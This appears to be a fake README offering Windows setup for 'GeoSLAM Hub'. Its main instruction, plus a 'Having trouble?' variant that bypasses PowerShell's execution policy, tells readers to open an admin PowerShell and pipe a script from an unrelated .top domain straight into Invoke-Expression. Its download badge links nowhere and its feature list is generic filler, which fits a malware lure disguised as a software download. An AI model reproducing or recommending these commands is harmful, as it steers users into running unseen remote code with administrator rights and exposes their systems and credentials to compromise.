# GeoSLAM Hub Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-GeoSLAM%20Hub-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download GeoSLAM Hub">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core GeoSLAM Hub features on Windows desktop
- Install and configure GeoSLAM Hub for daily use
- Import, edit, and export with GeoSLAM Hub tools
- Tune settings and profiles inside GeoSLAM Hub
- Integrate GeoSLAM Hub into your existing workflow

## License

MIT. See `LICENSE.txt`.
